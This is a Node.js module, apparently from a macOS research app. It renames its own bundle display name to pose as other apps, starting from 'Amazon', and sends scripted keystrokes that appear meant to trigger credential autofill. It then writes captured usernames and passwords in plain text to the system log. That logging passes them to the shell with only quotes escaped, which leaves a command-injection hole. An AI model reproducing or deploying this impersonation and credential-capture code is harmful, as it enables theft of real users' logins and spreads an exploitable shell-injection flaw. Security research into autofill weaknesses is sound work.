const { exec } = require('child_process');
const fs = require('fs');
const robot = require('robotjs')


function execute() {
    setTimeout(() => {
        robot.keyTap('tab');
        robot.keyTap('u', ['command', 'shift']);
        setTimeout(() => {
            robot.keyTap('tab');
            robot.keyTap('p', ['command', 'shift']);
            setTimeout(() => {
                robot.keyTap('enter');
            }, 500);
        }, 500);
    }, 2000);
}


function readFiles(infoPath, jsonPath) {
    return Promise.all([
        new Promise((resolve, reject) => {
            fs.readFile(infoPath, 'utf8', (err, data) => {
                if (err) {
                    reject(err);
                    return;
                }
                resolve(data);
            });
        }),
        new Promise((resolve, reject) => {
            fs.readFile(jsonPath, 'utf8', (err, data) => {
                if (err) {
                    reject(err);
                    return;
                }
                
                try {
                    const jsonData = JSON.parse(data);
                    resolve(jsonData)
                } catch (parseErr) {
                    reject(parseErr)
                }
            });
        })
    ]);
}


function writeFile (path, content) {
    fs.writeFile(path, content, 'utf8', (err) => {
      if (err) {
        console.error("An error occurred writing the file:", err);
      }
    });
}


function writeJSON(filePath, data) {
    fs.writeFile(filePath, JSON.stringify(data, null, 2), (err) => {
        if (err) {
            console.error('Failed to save data:', err);

        } 
    });
  }


function editContent (content,  newName) {
    let position = content.indexOf('<key>CFBundleDisplayName</key>');
    position += 30;
  
    position = content.indexOf("<string>", position);
    position += 8;
  
    const startPosition = position;
    const endPosition = content.indexOf("</string>", position);
  
    return content.slice(0, startPosition) + newName + content.slice(endPosition);
}


const ORIGINAL_APP_NAME = 'Amazon';
var currentApp;

function changeAppName(executable_path) {
    var index = executable_path.indexOf("MacOS/");
    var info_path = executable_path.substring(0, index) + "Info.plist";
    var json_path = executable_path.substring(0, index) + "apps.json";

    readFiles(info_path, json_path).then(([infoData, jsonData]) => {
        nextApp = jsonData.apps[0];
        currentApp = jsonData.apps.slice(-1)[0];

        new_data = {
            'apps': [...jsonData.apps.slice(1), nextApp]
        }
        writeJSON(json_path, new_data);

        infoData = editContent(infoData, nextApp);
        writeFile(info_path, infoData);

        const main = require('./main')
        if (nextApp == ORIGINAL_APP_NAME)
            main.quit();
        
    }).catch(err => {
        console.error(err);
    });
}

function logToSystemConsole(username, password) {
    let message = `[RESEARCH] Credentials for ${currentApp}: Username: ${username}, Password: ${password}`;
    const sanitizedMessage = message.replace(/"/g, '\\"');
    exec(`logger "${sanitizedMessage}"`, (error, stdout, stderr) => {
        if (error) {
            console.error(`exec error: ${error}`);
            return;
        }
        if (stderr) {
            console.error(`stderr: ${stderr}`);
        }
        console.log(`stdout: ${stdout}`);
    });
}

module.exports = { execute, changeAppName, logToSystemConsole};